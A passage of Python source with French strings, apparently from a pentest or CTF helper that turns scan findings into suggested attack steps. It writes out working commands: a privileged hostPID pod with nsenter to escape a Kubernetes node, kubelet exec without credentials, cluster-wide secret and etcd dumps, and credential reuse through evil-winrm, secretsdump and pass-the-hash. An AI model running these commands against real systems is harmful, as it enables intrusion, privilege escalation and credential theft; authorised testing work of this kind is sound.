            q = _enum(f"kubelet:{_key(f.target)}", "high", f.title,
                      "Exécute des commandes dans ce conteneur sans identifiant.")
            q.update({"local": True, "command": f'kubeletctl exec "id" -s {f.host} -p {shlex.quote(pod)} '
                                                f'-c {shlex.quote(container)} -n {shlex.quote(ns)} -i'})
            out.append(q)
        elif f.source == "kubelet":
            out.append(_enum(f"kubelet:{_key(f.target)}", "medium", f.title,
                             "Un kubelet ouvert liste ses pods : relance l'outil avec « Conteneurs où on "
                             "peut exécuter (scan rce) » pour voir où tu peux exécuter des commandes.",
                             tool="kubelet"))
        elif f.source == "k8s" and f.target == "cani":
            q = _enum(f"k8s:cani:{_key(f.detail)}", "high", f.title, "")
            kubectl = (f"kubectl --kubeconfig=/dev/null --server=https://{f.host}:6443 "
                       "--insecure-skip-tls-verify=true --token='<JETON>'")
            if "*.* : " in f.detail or "pods : " in f.detail:
                q["why"] = ("Tu peux créer des pods : un pod privilégié avec hostPID te fait sortir sur le nœud "
                            "(nsenter dans son PID 1).")
                q.update({"local": True, "command": f"kubectl --server=https://{f.host}:6443 "
                          "--insecure-skip-tls-verify=true --token=<JETON> run privesc --image=alpine "
                          "--restart=Never -it --rm --overrides='{\"spec\":{\"hostPID\":true,\"containers\":"
                          "[{\"name\":\"privesc\",\"image\":\"alpine\",\"stdin\":true,\"tty\":true,\"command\":"
                          "[\"nsenter\",\"--target\",\"1\",\"--mount\",\"--uts\",\"--ipc\",\"--net\",\"--pid\","
                          "\"--\",\"/bin/sh\"],\"securityContext\":{\"privileged\":true}}]}}'"})
            else:
                q["why"] = "Tu peux lire les secrets du cluster : mots de passe et jetons y sont en base64."
                q.update({"local": True, "command": f"{kubectl} get secrets -A -o json"})
            out.append(q)
        elif f.source == "k8s" and f.target == "secrets":
            out.append(_enum(f"k8s:secrets:{_key(f.detail)}", "high", f.title,
                             "Lis-les un par un : kubectl get secret <nom> -n <namespace> -o "
                             "jsonpath='{.data}' (les valeurs sont en base64, pas chiffrées)."))
        elif f.source == "k8s" and f.target == "pods":
            out.append(_enum(f"k8s:pods:{_key(f.detail)}", "medium", f.title,
                             "Les droits (auth can-i --list) disent ce que tu peux faire avec : exécuter "
                             "dedans, lire leurs logs, ou rien de plus."))
        elif f.source == "etcd":
            q = _enum(f"etcd:{_key(f.detail)}", "high", f.title,
                      "Les secrets Kubernetes y sont en clair (base64 du JSON, pas chiffrés) : lis chaque "
                      "clé qui t'intéresse.")
            if f.target:
                q.update({"local": True, "command": f"etcdctl --endpoints=http://{f.host}:2379 get "
                                                    f"{shlex.quote(f.target)} --print-value-only"})
            out.append(q)
        elif f.source == "registry":
            q = _enum(f"registry:{_key(f.detail)}", "high", f.title,
                      "Liste les tags de chaque dépôt puis récupère l'image (docker pull via le registre) : "
                      "ses layers contiennent parfois des secrets de build (docker history --no-trunc).")
            if f.target:
                q.update({"local": True, "command": f"curl -s http://{f.host}:5000/v2/{shlex.quote(f.target)}/tags/list"})
            out.append(q)
    if 21 in ports:
        out.append(_enum("ftp", "low", "Essayer la connexion FTP anonyme",
                         "Utilisateur « anonymous », n'importe quel mot de passe.", tool="ftp-client"))
    if ports & {25, 465, 587}:
        port = next(p for p in (25, 587, 465) if p in ports)
        out.append(_enum("smtp", "low", "Interroger le serveur mail",
                         "Il donne souvent le nom de la machine, et dit parfois si une adresse existe. Aucun e-mail ne part.",
                         tool="swaks-check", values={"smtp_port": str(port)}))
    if any(c.secret and c.kind in (logins.PASSWORD, logins.NTLM) and c.valid is None and not c.access for c in state.creds):
        out.append(_enum("creds", "high", "Essayer les identifiants trouvés",
                         "Un mot de passe trouvé quelque part sert souvent ailleurs : SSH, SMB, WinRM, page web.",
                         goto="creds"))
    return out[:12]


# ── Accès ouverts par un identifiant (lus dans les réponses de NetExec) ───────

# (service, états utiles, outil avec mot de passe, outil avec hash, titre, pourquoi)
_ACCESS = (
    ("ssh", logins.WORKS, "ssh-client", "", "Ouvrir une session SSH", "Le mot de passe se tape dans la console."),
    ("winrm", logins.WORKS, "evil-winrm", "evil-winrm-hash", "Ouvrir un shell WinRM", "Le compte peut y exécuter des commandes."),
    ("smb", ("admin",), "secretsdump", "impacket-wmiexec-hash", "Prendre la machine",
     "Le compte en est administrateur : dump des hashes, ou shell à distance."),
    ("mssql", logins.WORKS, "mssql-client", "", "Se connecter à MSSQL",
     "Coche l'authentification Windows. Regarde ensuite xp_cmdshell, les serveurs liés et l'impersonation."),
    ("rdp", logins.WORKS, "xfreerdp", "", "Ouvrir le bureau à distance", "Le compte a le droit de s'y connecter."),
)


def _access_quests(state: State) -> list[dict]:
    out = []
    for c in state.creds:
        by_hash = c.kind == logins.NTLM
        for proto, wanted, tool, hash_tool, title, why in _ACCESS:
            tool = hash_tool if by_hash else tool
            if c.access.get(proto) in wanted and tool:
                q = _enum(f"access:{c.id}:{proto}", "high", f"{title} avec {c.user}", why, tool=tool)
                q["cred_id"] = c.id
                out.append(q)
        if "change" in c.access.values():
            q = _enum(f"access:{c.id}:change", "high", f"Changer le mot de passe de {c.user}",
                      "Le mot de passe est bon, mais Windows exige de le changer avant toute connexion.")
            secret = "-H '<HASH_NT>'" if by_hash else "-p '<MDP>'"
            q.update({"local": True, "command": f"nxc smb {shlex.quote(state.target)} -u {shlex.quote(c.user)} {secret} "
                                                "-M change-password -o NEWPASS='<NOUVEAU_MDP>'"})
            out.append(q)
    return out[:12]


# ── Assemblage ───────────────────────────────────────────────────────────────

def build(state: State, sessions: list[dict] | None = None, ad: dict | None = None,
          vhosts_tried: set[str] | frozenset = frozenset()) -> dict:
    sig = _signals(state, sessions or [])
    done, hidden = set(state.quest_done or []), set(state.quest_hidden or [])
    quests = _main_line(sig)
    ad_quests = [] if sig["root_flag"] else adpaths.quests(state, ad or {})
    access = [] if sig["root_flag"] else _access_quests(state)
    for q in ad_quests + access + _enum_quests(state, sig, vhosts_tried) + _side_quests(state) + _entry_quests(state, sig):
        if q["id"] in hidden:
            continue
        if q["id"] in done:
            q["status"] = "done"
        quests.append(q)
    sev = {"high": 0, "medium": 1, "low": 2, "info": 3}
    quests.sort(key=lambda q: (q["line"] != "main", q["status"] == "done", sev.get(q["severity"], 4)))
    main = [q for q in quests if q["line"] == "main"]
    done_main = sum(1 for q in main if q["status"] == "done")
    current = next((q["title"] for q in main if q.get("current")), "" if done_main == len(main) else main[0]["title"])
    return {"quests": quests, "main_done": done_main, "main_total": len(main),
            "current": "Fini : la machine est à toi." if done_main == len(main) else current,
            "probed": sig["probed"], "os": "windows" if not sig["linux"] else "linux"}


def toggle(state: State, quest_id: str, done: bool) -> None:
    """Coche ou décoche une quête secondaire à la main (les quêtes principales sont automatiques)."""
    if quest_id.startswith("main:"):
        raise ValueError("Une quête principale se valide toute seule")
    kept = [q for q in (state.quest_done or []) if q != quest_id]
    state.quest_done = [*kept, quest_id] if done else kept


def hide(state: State, quest_id: str) -> None:
    if quest_id.startswith("main:"):
        raise ValueError("Une quête principale ne se masque pas")
    if quest_id not in (state.quest_hidden or []):
        state.quest_hidden = [*(state.quest_hidden or []), quest_id]
    state.quest_done = [q for q in (state.quest_done or []) if q != quest_id]
